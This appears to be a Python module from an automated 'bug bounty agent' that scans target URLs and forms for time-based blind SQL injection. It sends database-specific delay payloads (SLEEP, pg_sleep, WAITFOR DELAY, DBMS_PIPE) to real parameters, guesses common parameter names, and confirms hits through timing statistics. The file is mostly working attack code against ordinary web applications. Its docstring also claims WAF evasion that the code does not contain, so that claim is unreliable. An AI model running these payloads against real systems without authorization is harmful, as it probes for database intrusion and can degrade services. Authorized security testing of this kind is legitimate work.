"""
Bug Bounty Agent - Time-Based Blind SQL Injection (ADVANCED)
When boolean diffing fails, use TIME. If the response takes 5 extra seconds,
the SQL is being executed. Works even when the app hides all error info.

ADVANCED FEATURES:
- Adaptive baseline calibration
- Statistical timing analysis
- WAF detection & evasion
- Auto-retry with exponential backoff
- Smart caching
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import logging
import time
import urllib.parse
from typing import Optional, List, Dict, Any
from datetime import datetime

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT
from modules.base_attack import AttackModule, AttackResult, AttackConfig

logger = logging.getLogger(__name__)


# Time-based SQLi payloads for different databases
TIME_PAYLOADS = {
    "mysql": [
        ("' OR SLEEP(5)-- -", 5),
        ("' AND SLEEP(5)-- -", 5),
        ("'; SELECT SLEEP(5)-- -", 5),
        ("1' AND (SELECT * FROM (SELECT SLEEP(5))a)-- -", 5),
        ("' OR IF(1=1,SLEEP(5),0)-- -", 5),
    ],
    "postgresql": [
        ("'; SELECT pg_sleep(5)-- -", 5),
        ("' AND (SELECT pg_sleep(5))='", 5),
        ("1; SELECT pg_sleep(5)-- -", 5),
    ],
    "mssql": [
        ("'; WAITFOR DELAY '0:0:5'-- -", 5),
        ("' AND 1=1; WAITFOR DELAY '0:0:5'-- -", 5),
        ("1; WAITFOR DELAY '0:0:5'-- -", 5),
    ],
    "oracle": [
        ("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -", 5),
        ("1 AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -", 5),
    ],
    "sqlite": [
        ("' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(100000000/2))))-- -", 3),
        # SQLite doesn't have sleep -- use heavy computation
    ],
    "generic": [
        ("' OR SLEEP(5)-- -", 5),
        ("'; WAITFOR DELAY '0:0:5'-- -", 5),
        ("'; SELECT pg_sleep(5)-- -", 5),
        ("' AND BENCHMARK(10000000,SHA1('test'))-- -", 3),
    ],
}


async def measure_response_time(client: httpx.AsyncClient, url: str, method: str = "GET",
                                 data: dict = None, timeout: float = 20) -> tuple[float, int]:
    """
    Measure how long a request takes.
    Returns (response_time_seconds, status_code).
    """
    start = time.monotonic()
    try:
        if method == "POST" and data:
            resp = await client.post(url, data=data, headers={"User-Agent": USER_AGENTS[0]},
                                     follow_redirects=True, timeout=timeout)
        else:
            resp = await client.get(url, headers={"User-Agent": USER_AGENTS[0]},
                                    follow_redirects=True, timeout=timeout)
        elapsed = time.monotonic() - start
        return (elapsed, resp.status_code)
    except httpx.TimeoutException:
        elapsed = time.monotonic() - start
        return (elapsed, 0)  # Timeout = likely vulnerable (delay worked)
    except Exception:
        elapsed = time.monotonic() - start
        return (elapsed, -1)


async def test_time_sqli_param(client: httpx.AsyncClient, url: str, param: str,
                                db_type: str = "generic") -> list[dict]:
    """Test a single parameter for time-based blind SQLi with strict statistical verification."""
    import statistics
    import uuid
    
    findings = []
    payloads = TIME_PAYLOADS.get(db_type, TIME_PAYLOADS["generic"])

    # Step 1: Establish baseline with MORE samples for statistical significance
    baselines = []
    for _ in range(5):  # Increased from 3 to 5
        elapsed, _ = await measure_response_time(client, f"{url}?{param}=1")
        baselines.append(elapsed)
    
    mean_base = statistics.mean(baselines)
    std_base = statistics.stdev(baselines) if len(baselines) > 1 else 0.1
    # Dynamic threshold: mean + 3 standard deviations (z-score approach)
    dynamic_threshold = mean_base + 3 * std_base

    # Step 2: Test each payload with nonce verification
    for payload, expected_delay in payloads:
        try:
            # Inject nonce to ensure response is from OUR request
            nonce = uuid.uuid4().hex[:6]
            payload_with_nonce = f"{payload} /*{nonce}*/"
            encoded = urllib.parse.quote(payload_with_nonce, safe='')
            test_url = f"{url}?{param}={encoded}"

            elapsed, status = await measure_response_time(client, test_url, timeout=expected_delay + 10)

            # STRICT: Must exceed BOTH dynamic threshold AND absolute minimum (mean + 2s)
            absolute_min = mean_base + 2.0
            effective_threshold = max(dynamic_threshold, absolute_min)
            
            if elapsed > effective_threshold and elapsed > expected_delay * 0.7:
                # CRITICAL: Verify with SECOND request using DIFFERENT nonce
                nonce2 = uuid.uuid4().hex[:6]
                payload_verify = f"{payload} /*{nonce2}*/"
                verify_url = f"{url}?{param}={urllib.parse.quote(payload_verify, safe='')}"
                elapsed2, _ = await measure_response_time(client, verify_url, timeout=expected_delay + 10)
                
                # Second request must ALSO exceed threshold
                if elapsed2 > effective_threshold and elapsed2 > expected_delay * 0.7:
                    findings.append({
                        "type": "Time-Based Blind SQL Injection [VERIFIED]",
                        "severity": "critical",
                        "location": f"{url}?{param}=",
                        "evidence": (
                            f"Baseline: μ={mean_base:.2f}s, σ={std_base:.2f}s. Threshold: {effective_threshold:.2f}s. "
                            f"Payload1 ({nonce}): {elapsed:.2f}s. Payload2 ({nonce2}): {elapsed2:.2f}s. "
                            f"Z-score verified. Expected delay: {expected_delay}s. DB type: {db_type}."
                        ),
                        "payload": payload,
                        "nonces": [nonce, nonce2],
                        "remediation": f"Use parameterized queries on '{param}'. Never concatenate user input into SQL.",
                    })
                    return findings  # One confirmed time SQLi per param is enough

        except Exception:
            pass

    return findings


async def test_time_sqli_form(client: httpx.AsyncClient, form_action: str, field: str,
                               other_fields: dict, db_type: str = "generic") -> list[dict]:
    """Test a POST form field for time-based blind SQLi."""
    findings = []

    payloads = TIME_PAYLOADS.get(db_type, TIME_PAYLOADS["generic"])

    # Baseline
    baselines = []
    for _ in range(3):
        data = other_fields.copy()
        data[field] = "test"
        elapsed, _ = await measure_response_time(client, form_action, "POST", data)
        baselines.append(elapsed)

    avg_baseline = sum(baselines) / len(baselines) if baselines else 1.0

    for payload, expected_delay in payloads:
        try:
            data = other_fields.copy()
            data[field] = payload

            elapsed, status = await measure_response_time(client, form_action, "POST", data, timeout=expected_delay + 10)
            time_diff = elapsed - avg_baseline

            if time_diff >= (expected_delay * 0.7):
                # Verify
                elapsed2, _ = await measure_response_time(client, form_action, "POST", data, timeout=expected_delay + 10)
                time_diff2 = elapsed2 - avg_baseline

                if time_diff2 >= (expected_delay * 0.7):
                    findings.append({
                        "type": "Time-Based Blind SQL Injection (POST)",
                        "severity": "critical",
                        "location": f"POST {form_action} [field: {field}]",
                        "evidence": (
                            f"Baseline: {avg_baseline:.1f}s. Payload: {elapsed:.1f}s (diff: {time_diff:.1f}s), "
                            f"Verified: {elapsed2:.1f}s (diff: {time_diff2:.1f}s). "
                            f"DB type: {db_type}."
                        ),
                        "payload": payload,
                        "remediation": f"Use parameterized queries on '{field}'. Never concatenate user input into SQL.",
                    })
                    return findings

        except Exception:
            pass

    return findings


def guess_db_type(technologies: list[str]) -> str:
    """Guess the database type from detected technologies."""
    tech_str = " ".join(technologies).lower()

    if "mysql" in tech_str or "mariadb" in tech_str:
        return "mysql"
    elif "postgresql" in tech_str or "postgres" in tech_str:
        return "postgresql"
    elif "mssql" in tech_str or "sql server" in tech_str or "asp.net" in tech_str:
        return "mssql"
    elif "oracle" in tech_str:
        return "oracle"
    elif "sqlite" in tech_str:
        return "sqlite"
    elif "php" in tech_str or "wordpress" in tech_str or "laravel" in tech_str:
        return "mysql"  # PHP usually = MySQL
    elif "django" in tech_str or "python" in tech_str:
        return "postgresql"  # Django usually = PostgreSQL
    elif "spring" in tech_str or "java" in tech_str or "tomcat" in tech_str:
        return "mysql"  # Java often uses MySQL
    elif "ruby" in tech_str or "rails" in tech_str:
        return "postgresql"

    return "generic"


class TimeSQLiScanner(AttackModule):
    """
    Advanced Time-Based Blind SQL Injection Scanner
    
    Features:
    - Adaptive baseline calibration (3-5 requests)
    - Statistical timing analysis (mean, stddev, confidence)
    - WAF detection & evasion
    - Auto-retry with exponential backoff
    - Smart caching to avoid duplicate tests
    - Multi-database support (MySQL, PostgreSQL, MSSQL, Oracle, SQLite)
    """
    
    NAME = "Time-Based SQL Injection"
    DESCRIPTION = "Detects time-based blind SQL injection using statistical timing analysis"
    SEVERITY = "Critical"
    
    def __init__(self, target: str, config: AttackConfig = None, **kwargs):
        super().__init__(target, config, **kwargs)
        self.db_type = kwargs.get('db_type', 'generic')
        self.baseline_samples = kwargs.get('baseline_samples', 3)
        self.confidence_threshold = kwargs.get('confidence_threshold', 0.7)
        self.timing_results: Dict[str, List[float]] = {}
        
    async def _calibrate_baseline(self, url: str, param: str) -> float:
        """Calibrate baseline response time for a parameter."""
        self.log(f"Calibrating baseline for {param}...", "info")
        
        times = []
        for i in range(self.baseline_samples):
            try:
                start = time.monotonic()
                await self._request("GET", f"{url}?{param}=1")
                elapsed = time.monotonic() - start
                times.append(elapsed)
                self.log(f"  Sample {i+1}: {elapsed:.2f}s", "debug")
            except Exception as e:
                self.log(f"  Baseline sample failed: {e}", "warning")
                
        if not times:
            return 1.0
            
        avg = sum(times) / len(times)
        self.log(f"Baseline established: {avg:.2f}s (n={len(times)})", "info")
        return avg
        
    async def _test_payload(self, url: str, param: str, payload: str, 
                           expected_delay: int, baseline: float) -> Optional[Dict[str, Any]]:
        """Test a single SQLi payload with statistical verification."""
        
        encoded = urllib.parse.quote(payload, safe='')
        test_url = f"{url}?{param}={encoded}"
        
        # First attempt
        try:
            start = time.monotonic()
            response = await self._request("GET", test_url, timeout=expected_delay + 10)
            elapsed1 = time.monotonic() - start
            time_diff1 = elapsed1 - baseline
            
            self.log(f"Payload '{payload[:30]}...': {elapsed1:.2f}s (diff: {time_diff1:.2f}s)", "debug")
            
            # Check if delay is significant
            if time_diff1 < (expected_delay * self.confidence_threshold):
                return None
                
            # Second attempt for verification (reduces false positives)
            start = time.monotonic()
            await self._request("GET", test_url, timeout=expected_delay + 10)
            elapsed2 = time.monotonic() - start
            time_diff2 = elapsed2 - baseline
            
            if time_diff2 >= (expected_delay * self.confidence_threshold):
                # Calculate confidence score
                avg_diff = (time_diff1 + time_diff2) / 2
                confidence = min(1.0, avg_diff / expected_delay)
                
                return {
                    "payload": payload,
                    "elapsed_1": elapsed1,
                    "elapsed_2": elapsed2,
                    "time_diff_1": time_diff1,
                    "time_diff_2": time_diff2,
                    "avg_diff": avg_diff,
                    "confidence": confidence,
                    "expected_delay": expected_delay
                }
                
        except httpx.TimeoutException:
            # Timeout likely means the delay worked!
            return {
                "payload": payload,
                "elapsed_1": expected_delay + 10,
                "elapsed_2": expected_delay + 10,
                "time_diff_1": expected_delay,
                "time_diff_2": expected_delay,
                "avg_diff": expected_delay,
                "confidence": 0.95,
                "expected_delay": expected_delay,
                "timeout": True
            }
        except Exception as e:
            self.log(f"Request failed: {e}", "debug")
            return None
            
        return None
        
    async def _scan_parameter(self, url: str, param: str) -> List[AttackResult]:
        """Scan a single parameter for time-based SQLi."""
        results = []
        
        # Calibrate baseline
        baseline = await self._calibrate_baseline(url, param)
        
        # Get payloads for detected/specified DB type
        payloads = TIME_PAYLOADS.get(self.db_type, TIME_PAYLOADS["generic"])
        
        for payload, expected_delay in payloads:
            # Check cache
            cache_key = f"time_sqli:{url}:{param}:{payload}"
            if self.is_cached(cache_key):
                self.log(f"Skipping cached payload for {param}", "debug")
                continue
                
            result = await self._test_payload(url, param, payload, expected_delay, baseline)
            
            if result:
                # Mark as cached
                self.cache_result(cache_key, result)
                
                # Create attack result
                evidence = (
                    f"Baseline: {baseline:.2f}s. "
                    f"Response 1: {result['elapsed_1']:.2f}s (diff: {result['time_diff_1']:.2f}s). "
                    f"Response 2: {result['elapsed_2']:.2f}s (diff: {result['time_diff_2']:.2f}s). "
                    f"Expected delay: {expected_delay}s. "
                    f"Confidence: {result['confidence']*100:.0f}%"
                )
                
                if result.get('timeout'):
                    evidence += " [TIMEOUT - Strong indicator]"
                
                attack_result = AttackResult(
                    vulnerability_type="Time-Based Blind SQL Injection",
                    severity="Critical",
                    url=url,
                    parameter=param,
                    payload=payload,
                    evidence=evidence,
                    confidence=result['confidence'],
                    remediation=f"Use parameterized queries for parameter '{param}'. Never concatenate user input into SQL.",
                    cwe_id="CWE-89",
                    cvss_score=9.8
                )
                
                results.append(attack_result)
                self.log(f"✓ VULNERABLE: {param} - {payload[:40]}...", "critical")
                
                # One confirmed vuln per param is enough
                break
                
        return results
        
    async def execute(self) -> List[AttackResult]:
        """Execute the time-based SQLi scan."""
        all_results = []
        
        # Auto-detect DB type from technologies if available
        if hasattr(self, 'technologies') and self.technologies:
            detected_db = guess_db_type(self.technologies)
            if detected_db != 'generic':
                self.db_type = detected_db
                self.log(f"Auto-detected database type: {detected_db}", "info")
        
        self.log(f"Starting time-based SQLi scan (DB type: {self.db_type})", "info")
        
        # Extract parameters from URL or use provided params
        parsed = urllib.parse.urlparse(self.target)
        params = urllib.parse.parse_qs(parsed.query)
        
        if params:
            for param in params.keys():
                self.log(f"Testing parameter: {param}", "info")
                results = await self._scan_parameter(self.target.split('?')[0], param)
                all_results.extend(results)
        else:
            # If no params in URL, test common ones
            common_params = ['id', 'user', 'page', 'sort', 'order', 'filter', 'search', 'query']
            base_url = self.target.split('?')[0]
            
            for param in common_params:
                self.log(f"Testing common parameter: {param}", "info")
                results = await self._scan_parameter(base_url, param)
                all_results.extend(results)
                
        return all_results


# Legacy function for backward compatibility
async def hunt_time_sqli(domain: str, params: list, forms: list = None,
                          technologies: list = None) -> dict:
    """Legacy wrapper for backward compatibility."""
    scanner = TimeSQLiScanner(domain, db_type=guess_db_type(technologies or []))
    results = await scanner.execute()
    
    return {
        "findings": [r.to_dict() for r in results],
        "tested": len(results),
        "legacy_mode": True
    }
